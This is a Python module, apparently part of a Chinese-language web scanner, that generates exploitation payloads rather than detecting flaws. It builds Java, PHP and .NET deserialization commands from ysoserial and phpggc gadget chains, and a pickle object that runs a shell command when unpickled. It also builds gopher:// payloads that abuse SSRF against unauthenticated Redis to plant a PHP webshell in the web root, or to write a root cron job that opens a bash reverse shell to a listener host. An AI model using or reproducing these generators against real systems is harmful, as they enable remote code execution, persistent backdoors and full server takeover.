"""
利用载荷生成器（Java / PHP / Python / .NET / Gopher-Redis）
Author: 火柴 | GitHub: huocai250

不是「检测」模块，而是给手工利用阶段用的生成器：
    python main.py --target http://T --gen-payload java --gen-cmd "id"
    python main.py --target http://T --gen-payload gopher-redis --gen-cmd "id"

输出可直接复制的命令（ysoserial / phpggc / pickle）或 URL 编码后的
gopher:// 载荷（配合 SSRF 打内网 Redis 写 WebShell）。
"""
import base64
import pickle  # 仅用于生成演示载荷

JAVA_CHAINS = ["CommonsCollections1", "CommonsCollections5", "CommonsCollections6",
               "CommonsBeanutils1", "Groovy1", "Spring1", "Hibernate1",
               "JRMPClient", "URLDNS"]

PHP_CHAINS = ["Laravel/RCE1", "Symfony/RCE4", "Monolog/RCE1", "Guzzle/RCE1",
              "WordPress/RCE1", "ThinkPHP/RCE1", "Doctrine/RCE1", "Yii/RCE1"]


def java_cmd(cmd: str, chain: str = "CommonsCollections6") -> str:
    return (f"java -jar ysoserial.jar {chain} '{cmd}' | base64 -w0\n"
            "# 或直接投递: java -jar ysoserial.jar "
            f"{chain} '{cmd}' > payload.bin")


def php_cmd(cmd: str, chain: str = "ThinkPHP/RCE1") -> str:
    return (f"phpggc {chain} system '{cmd}' -b\n"
            f"# 或: phpggc {chain} system '{cmd}' | base64 -w0")


def python_demo(cmd: str = "id") -> str:
    """演示用：任何反序列化的 pickle 都会在 __reduce__ 里执行命令。"""
    class _Exploit:
        def __reduce__(self):
            import os
            return (os.system, (cmd,))

    return base64.b64encode(pickle.dumps(_Exploit())).decode()


def dotnet_cmd(cmd: str = "id") -> str:
    return (f"ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate "
            f"-o base64 -c \"{cmd}\"")


def gopher_redis_webshell(host: str, port: int, path: str = "/var/www/html/wvs.php",
                          php: str = "<?php system($_GET['c']); ?>") -> str:
    """构造 gopher:// 载荷：CONFIG SET dir + dbfilename 写 WebShell。

    用 RESP 协议批量命令实现（Redis 未授权时的经典打法）。
    """
    cmds = [
        ["CONFIG", "SET", "dir", path.rsplit("/", 1)[0]],
        ["CONFIG", "SET", "dbfilename", path.rsplit("/", 1)[1]],
        ["SET", "wvs", php],
        ["SAVE"],
    ]
    payload = ""
    for c in cmds:
        payload += f"*{len(c)}\r\n"
        for part in c:
            payload += f"${len(part)}\r\n{part}\r\n"
    # gopher 需要把 \r\n 编码成 %0d%0a，且再对 % 编码一次
    encoded = payload.replace("%", "%25")
    encoded = encoded.replace("\r\n", "%0d%0a")
    return f"gopher://{host}:{port}/_{encoded}"


def gopher_redis_cron(host: str, port: int, ip: str = "10.0.0.1",
                      port2: int = 4444) -> str:
    """Redis 写 cron 反弹 shell（Linux 目标）。"""
    cron = f"\n\n*/1 * * * * bash -i >& /dev/tcp/{ip}/{port2} 0>&1\n\n"
    cmds = [
        ["CONFIG", "SET", "dir", "/var/spool/cron/"],
        ["CONFIG", "SET", "dbfilename", "root"],
        ["SET", "wvs", cron],
        ["SAVE"],
    ]
    payload = ""
    for c in cmds:
        payload += f"*{len(c)}\r\n"
        for part in c:
            payload += f"${len(part)}\r\n{part}\r\n"
    encoded = payload.replace("%", "%25").replace("\r\n", "%0d%0a")
    return f"gopher://{host}:{port}/_{encoded}"


def generate(kind: str, cmd: str = "id", **kw) -> str:
    kind = (kind or "").lower()
    if kind in ("java", "ysoserial"):
        return java_cmd(cmd, kw.get("chain") or "CommonsCollections6")
    if kind in ("php", "phpggc"):
        return php_cmd(cmd, kw.get("chain") or "ThinkPHP/RCE1")
    if kind in ("python", "pickle"):
        return python_demo(cmd)
    if kind in ("dotnet", "net"):
        return dotnet_cmd(cmd)
    if kind in ("gopher-redis", "redis"):
        return gopher_redis_webshell(kw.get("host", "127.0.0.1"),
                                     int(kw.get("port", 6379)),
                                     kw.get("path", "/var/www/html/wvs.php"))
    if kind in ("gopher-cron", "cron"):
        return gopher_redis_cron(kw.get("host", "127.0.0.1"),
                                 int(kw.get("port", 6379)),
                                 kw.get("lhost", "10.0.0.1"),
                                 int(kw.get("lport", 4444)))
    raise ValueError(f"未知类型: {kind}（可选 java/php/python/dotnet/"
                     "gopher-redis/gopher-cron）")
